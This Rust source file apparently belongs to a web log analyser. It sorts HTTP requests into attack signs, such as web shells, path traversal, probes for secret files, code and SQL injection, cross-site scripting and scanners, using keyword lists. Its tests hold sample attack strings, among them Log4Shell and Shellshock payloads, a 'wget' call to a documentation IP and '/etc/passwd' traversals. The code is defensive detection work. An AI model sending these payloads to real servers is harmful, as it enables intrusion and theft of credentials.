//! What a request looks like (ADR 0018).
//!
//! The words are looked for in a [`Plain`] request: decoded, in lowercase. They are chosen to be rare in
//! honest requests rather than to catch everything, since a sign that is often wrong is one nobody
//! reads. The most telling sign comes first ([`Sign::ALL`]).

use tw_schema::{Sign, Verb};

use super::plain::{Plain, plain};

/// What the signs are looked for in.
pub(super) struct Request<'a> {
    pub(super) verb: Option<&'a Verb>,
    pub(super) uri: &'a Plain,
    pub(super) status: u16,
    pub(super) referrer: &'a [u8],
    pub(super) user_agent: &'a [u8],
}

/// The most telling sign of `request`, if it has one.
pub(super) fn sign(request: &Request<'_>) -> Option<Sign> {
    Sign::ALL.into_iter().find(|sign| match sign {
        Sign::WebShell => is_web_shell(request.uri),
        Sign::PathTraversal => leaves_the_site(request.uri),
        Sign::SecretFile => is_secret_file(request.uri),
        Sign::CodeInjection => is_code(request),
        Sign::FileInclusion => {
            has_any(&request.uri.query, OTHER_FILES) || has_any(&request.uri.path, SYSTEM_FILES)
        }
        Sign::SqlInjection => has_any(&request.uri.query, SQL) || has_any(&request.uri.path, SQL),
        Sign::CrossSiteScripting => {
            has_any(&request.uri.query, SCRIPTS) || has_any(&request.uri.path, SCRIPTS)
        }
        Sign::LoginRefused => is_login_refused(request),
        Sign::Scanner => is_scanner(request.user_agent),
    })
}

/// Pages known as web shells.
const SHELLS: &[&str] = &[
    "0byt3m1n1.php",
    "alfa.php",
    "b374k.php",
    "c100.php",
    "c99.php",
    "cmd.jsp",
    "cmd.php",
    "indoxploit.php",
    "leafmailer.php",
    "r57.php",
    "shell.jsp",
    "shell.php",
    "webshell.php",
    "wp-shell.php",
    "wso.php",
    "wsoyanz.php",
];

/// Endings of the pages a server runs.
const RUN: &[&str] = &[
    ".php", ".php5", ".php7", ".phtml", ".phar", ".jsp", ".jspx", ".asp", ".aspx", ".ashx", ".cgi",
];

/// Folders that hold what visitors sent, or nothing to run.
const NOTHING_TO_RUN: &[&str] = &["uploads", ".well-known"];

/// A page known as a web shell, or any page to run where there should be none.
fn is_web_shell(uri: &Plain) -> bool {
    let Some(last) = uri.names().last() else {
        return false;
    };
    if SHELLS.iter().any(|shell| shell.as_bytes() == last) {
        return true;
    }
    let runs = RUN.iter().any(|end| last.ends_with(end.as_bytes()));
    // Sites put an empty one in their folders, to hide the list of files.
    let is_index = last.starts_with(b"index.");
    runs && !is_index
        && uri.names().any(|name| {
            NOTHING_TO_RUN
                .iter()
                .any(|folder| folder.as_bytes() == name)
        })
}

/// A path that goes above the folder of the site. One that goes up and stays inside, as an old
/// crawler may write, does not.
fn leaves_the_site(uri: &Plain) -> bool {
    let mut depth = 0_usize;
    let mut names = uri.names().peekable();
    while let Some(name) = names.next() {
        match name {
            b"." => {}
            // Tomcat takes `..;` for `..`.
            b".." | b"..;" => match depth.checked_sub(1) {
                Some(above) => depth = above,
                None => return true,
            },
            // `/static../secret`: nginx, when a slash is missing in its settings.
            _ if name.ends_with(b"..") && !name.ends_with(b"...") && names.peek().is_some() => {
                return true;
            }
            _ => depth += 1,
        }
    }
    false
}

/// Folders and files of a project or of a user, which no site means to serve.
const SECRET_NAMES: &[&str] = &[
    ".aws",
    ".bash_history",
    ".docker",
    ".env",
    ".git",
    ".git-credentials",
    ".hg",
    ".htpasswd",
    ".kube",
    ".my.cnf",
    ".netrc",
    ".npmrc",
    ".pgpass",
    ".ssh",
    ".svn",
    "docker-compose.yaml",
    "docker-compose.yml",
    "id_ecdsa",
    "id_ed25519",
    "id_rsa",
    "phpinfo.php",
];

/// The ends of copies and dumps.
const SECRET_ENDS: &[&str] = &[
    ".bak",
    ".key",
    ".old",
    ".pem",
    ".sql",
    ".sql.bz2",
    ".sql.gz",
    ".sql.xz",
    ".sql.zip",
    ".sqlite",
    ".swp",
    "/actuator/env",
    "/actuator/heapdump",
];

/// Most names in the path of a secret file. A forge such as Gitea serves the files of others, dumps and
/// `.env` included, under longer ones: `/user/repo/src/branch/main/.env`.
const SECRET_DEPTH: usize = 4;

fn is_secret_file(uri: &Plain) -> bool {
    let mut names: Vec<&[u8]> = uri.names().take(SECRET_DEPTH + 1).collect();
    // What is in `.git` is the same secret, however deep.
    if let Some(folder) = names.iter().position(|name| *name == b".git") {
        names.truncate(folder + 1);
    }
    if names.len() > SECRET_DEPTH {
        return false;
    }
    let is_secret = |name: &&[u8]| {
        SECRET_NAMES.iter().any(|secret| secret.as_bytes() == *name)
            // `.env.production`, `wp-config.php.save`: copies, served as plain text.
            || name.starts_with(b".env.")
            || name.starts_with(b"wp-config.php.")
            || name.starts_with(b"wp-config.php~")
    };
    names.iter().any(is_secret)
        || SECRET_ENDS
            .iter()
            .any(|end| uri.path.ends_with(end.as_bytes()))
}

/// Code, or the pages of known flaws that run it.
const CODE: &[&str] = &[
    "<?php",
    "/_ignition/execute-solution",
    "/bin/bash",
    "/bin/sh",
    "/boaform/",
    "/cgi-bin/luci",
    "/eval-stdin.php",
    "/goform/",
    "/hnap1",
    "allow_url_include",
    "auto_prepend_file",
    "base64_decode(",
    "call_user_func_array",
    "class.module.classloader",
    "cmd.exe",
    "data://text",
    "expect://",
    "java.lang.",
    "passthru(",
    "php://filter",
    "php://input",
    "powershell",
    "shell_exec",
    "{{7*7}}",
];

/// Log4Shell, plain or hidden (`${${lower:j}ndi:…`), and Shellshock. Sent in any part of a request.
const CODE_ANYWHERE: &[&str] = &["${jndi:", "${${", "() {"];

/// What ends a command, or starts one inside another.
const BEFORE_A_COMMAND: &[&str] = &[";", "|", "&&", "`", "$("];

const COMMANDS: &[&str] = &[
    "bash", "cat", "chmod", "curl", "echo", "id", "ls", "nc", "nslookup", "perl", "ping", "python",
    "python3", "sh", "sleep", "uname", "wget", "whoami",
];

fn is_code(request: &Request<'_>) -> bool {
    let uri = request.uri;
    let says = |text: &[u8]| has_any(text, CODE) || has_any(text, CODE_ANYWHERE) || runs(text);
    says(&uri.path)
        || says(&uri.query)
        || has_any(&plain(request.referrer), CODE_ANYWHERE)
        || has_any(&plain(request.user_agent), CODE_ANYWHERE)
}

/// Whether `text` holds a command after what separates two: `;wget http://…`, `$(id)`.
fn runs(text: &[u8]) -> bool {
    BEFORE_A_COMMAND.iter().any(|before| {
        places(text, before.as_bytes()).any(|at| {
            let rest = text[at + before.len()..].trim_ascii_start();
            COMMANDS.iter().any(|command| {
                // `;id=3` is a parameter.
                rest.strip_prefix(command.as_bytes()).is_some_and(|after| {
                    after.first().is_none_or(|next| b" ;|&`)<>$".contains(next))
                })
            })
        })
    })
}

/// Files of the system, known on any machine.
const SYSTEM_FILES: &[&str] = &[
    "/etc/passwd",
    "/etc/shadow",
    "/proc/self/",
    "/windows/win.ini",
];

/// Ways for a page to be given another file.
const OTHER_FILES: &[&str] = &[
    "../..",
    "/etc/hosts",
    "/etc/passwd",
    "/etc/shadow",
    "/proc/self/",
    "/win.ini",
    "file:///",
];

const SQL: &[&str] = &[
    "' and '",
    "' or '",
    "' or 1",
    "\" or \"",
    "and 1=1",
    "benchmark(",
    "concat(0x",
    "extractvalue(",
    "information_schema",
    "into outfile",
    "load_file(",
    "or 1=1",
    "pg_sleep(",
    "select sleep(",
    "union all select",
    "union select",
    "updatexml(",
    "waitfor delay",
    "xp_cmdshell",
];

const SCRIPTS: &[&str] = &[
    "<iframe",
    "<script",
    "<svg",
    "document.cookie",
    "onerror=",
    "onload=",
];

/// Names of the pages where people log in.
const LOGIN_PAGES: &[&str] = &["login", "signin", "sign_in", "auth", "session"];

/// A login that failed. WordPress shows its page again, with 200, and sends elsewhere the ones that
/// are right.
fn is_login_refused(request: &Request<'_>) -> bool {
    if request.status == 401 {
        return true;
    }
    if request.verb.is_none_or(|verb| verb.as_str() != "POST") {
        return false;
    }
    let Some(last) = request.uri.names().last() else {
        return false;
    };
    match request.status {
        200 => last == b"wp-login.php",
        403 | 422 | 429 => has_any(last, LOGIN_PAGES),
        _ => false,
    }
}

/// Tools that look for flaws, as they name themselves unless told not to.
const SCANNERS: &[&str] = &[
    "acunetix",
    "arachni",
    "dirbuster",
    "dirsearch",
    "feroxbuster",
    "fuzz faster u fool",
    "gobuster",
    "l9explore",
    "masscan",
    "nessus",
    "nikto",
    "nmap scripting engine",
    "nuclei",
    "openvas",
    "sqlmap",
    "wfuzz",
    "wpscan",
    "zgrab",
];

fn is_scanner(user_agent: &[u8]) -> bool {
    has_any(&user_agent.to_ascii_lowercase(), SCANNERS)
}

fn has_any(text: &[u8], words: &[&str]) -> bool {
    words
        .iter()
        .any(|word| places(text, word.as_bytes()).next().is_some())
}

/// Where `word`, which is not empty, is in `text`.
fn places<'t>(text: &'t [u8], word: &'t [u8]) -> impl Iterator<Item = usize> + 't {
    let first = word.first().copied();
    text.iter()
        .enumerate()
        .filter(move |(at, byte)| Some(**byte) == first && text[*at..].starts_with(word))
        .map(|(at, _)| at)
}

#[cfg(test)]
mod tests {
    use super::*;

    struct Sent {
        verb: &'static str,
        status: u16,
        referrer: &'static str,
        user_agent: &'static str,
    }

    const GET: Sent = Sent {
        verb: "GET",
        status: 404,
        referrer: "",
        user_agent: "",
    };

    fn sign_of(uri: &str, sent: &Sent) -> Option<Sign> {
        sign(&Request {
            verb: Some(&Verb::new(sent.verb).unwrap()),
            uri: &Plain::of(uri.as_bytes()),
            status: sent.status,
            referrer: sent.referrer.as_bytes(),
            user_agent: sent.user_agent.as_bytes(),
        })
    }

    #[track_caller]
    fn all(sign: Sign, uris: &[&str]) {
        for uri in uris {
            assert_eq!(sign_of(uri, &GET), Some(sign), "{uri}");
        }
    }

    #[test]
    fn attacks_have_their_sign() {
        all(
            Sign::WebShell,
            &[
                "/c99.php",
                "/images/Shell.php?cmd=id",
                "/wp-content/uploads/2026/12/a.php",
                "/uploads/x.phtml",
                "/.well-known/acme-challenge/x.php",
            ],
        );
        all(
            Sign::PathTraversal,
            &[
                "/../../etc/passwd",
                "/cgi-bin/.%2e/.%2e/.%2e/etc/passwd",
                "/icons/%%32%65%%32%65/%%32%65%%32%65/etc/passwd",
                "/public/plugins/alertlist/..%2f..%2f..%2f..%2fetc/passwd",
                "/static../app/settings.py",
                "/a/..;/..;/manager/html",
            ],
        );
        all(
            Sign::SecretFile,
            &[
                "/.env",
                "/api/.env.production",
                "/%2eenv",
                "/.git/config",
                "/app/.git/objects/ab/cd/ef",
                "/.aws/credentials",
                "/wp-config.php.save",
                "/wp-config.php~",
                "/backup.sql.gz",
                "/site.key",
                "/actuator/env",
            ],
        );
        all(
            Sign::CodeInjection,
            &[
                "/?x=${jndi:ldap://203.0.113.9/a}",
                "/?x=%24%7B%24%7Blower%3Aj%7Dndi",
                "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
                "/?a=1;wget+http://203.0.113.9/x",
                "/ping?host=127.0.0.1%7Cid",
                "/ping?host=$(id)",
                "/ping?host=a%26%26cat%20/etc/hostname",
                "/index.php?s=/index/think/app/invokefunction&function=call_user_func_array",
                "/cgi-bin/luci/;stok=/locale",
                "/?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input",
            ],
        );
        all(
            Sign::FileInclusion,
            &[
                "/?page=../../../../etc/passwd",
                "/?page=....//....//etc/passwd",
                "/?file=file:///etc/hostname",
                "//etc/passwd",
                "/?f=C:\\Windows\\win.ini",
            ],
        );
        all(
            Sign::SqlInjection,
            &[
                "/?id=1+UNION/**/ALL%20SELECT+1,2",
                "/?id=1'%20OR%20'1'='1",
                "/item/1%20and%201=1",
                "/?id=1;select+pg_sleep(5)",
            ],
        );
        all(
            Sign::CrossSiteScripting,
            &[
                "/?q=%3CScript%3Ealert(1)",
                "/?q=<img+src=x+onerror=alert(1)>",
            ],
        );
    }

    #[test]
    fn honest_requests_have_none() {
        for uri in [
            "/",
            "*",
            "",
            "/index.html?utm_source=news&id=3",
            "/a/../b/style.css",
            "/wiki/What...",
            "/wiki/Wait.../x",
            "/wiki/AC..",
            "/uploads/photo.jpg",
            "/uploads/index.php",
            "/index.php",
            "/upload.php",
            "/wp-config.php",
            "/environment",
            "/.well-known/acme-challenge/abc",
            "/.well-known/security.txt",
            "/user/repo.git/info/refs?service=git-upload-pack",
            "/user/repo/src/branch/main/.env.example",
            "/user/repo/raw/branch/main/schema.sql",
            "/search?q=select+a+union+rep",
            "/search?q=cats+and+dogs",
            "/search?q=o'reilly+or+o'neil",
            "/?a=1;id=3",
            "/?a=1&id=3",
            "/?q=a|b",
            "/?next=/account/../home",
            "/?q=%F0%9F%8E%84",
            "/?price=100%",
            "/keyboard",
        ] {
            assert_eq!(sign_of(uri, &GET), None, "{uri}");
        }
    }

    #[test]
    fn some_code_is_sent_beside_the_path() {
        for (referrer, user_agent) in [
            ("", "${jndi:ldap://203.0.113.9/a}"),
            ("${${::-j}ndi:rmi://x}", ""),
            ("", "() { :; }; /bin/bash -c id"),
        ] {
            let sent = Sent {
                referrer,
                user_agent,
                ..GET
            };
            assert_eq!(sign_of("/", &sent), Some(Sign::CodeInjection));
        }
        // What a browser says of itself is not a command.
        let sent = Sent {
            referrer: "https://site.example/?a=1;id",
            user_agent: "Mozilla/5.0 (X11; Linux x86_64) sh",
            ..GET
        };
        assert_eq!(sign_of("/", &sent), None);
    }

    #[test]
    fn a_login_is_refused_with_401_or_in_the_way_of_the_page() {
        let sent = |verb, status| Sent {
            verb,
            status,
            ..GET
        };
        let refused = Some(Sign::LoginRefused);
        for (uri, verb, status, expected) in [
            ("/admin", "GET", 401, refused),
            ("/wp-login.php", "POST", 200, refused),
            ("/wp-login.php", "POST", 302, None),
            ("/wp-login.php", "GET", 200, None),
            ("/users/Login", "POST", 403, refused),
            ("/api/session", "POST", 422, refused),
            ("/api/orders", "POST", 422, None),
            ("/login", "GET", 403, None),
            ("/login", "POST", 200, None),
            ("/", "POST", 403, None),
        ] {
            assert_eq!(
                sign_of(uri, &sent(verb, status)),
                expected,
                "{verb} {uri} {status}"
            );
        }
    }

    #[test]
    fn a_tool_is_known_by_the_name_it_gives() {
        let sent = |user_agent| Sent { user_agent, ..GET };
        let nikto = sent("Mozilla/5.00 (Nikto/2.5.0)");
        assert_eq!(sign_of("/", &nikto), Some(Sign::Scanner));
        assert_eq!(sign_of("/", &sent("sqlmap/1.8")), Some(Sign::Scanner));
        assert_eq!(sign_of("/", &sent("curl/8.5")), None);
        // What is asked says more.
        assert_eq!(sign_of("/.env", &nikto), Some(Sign::SecretFile));
    }
}
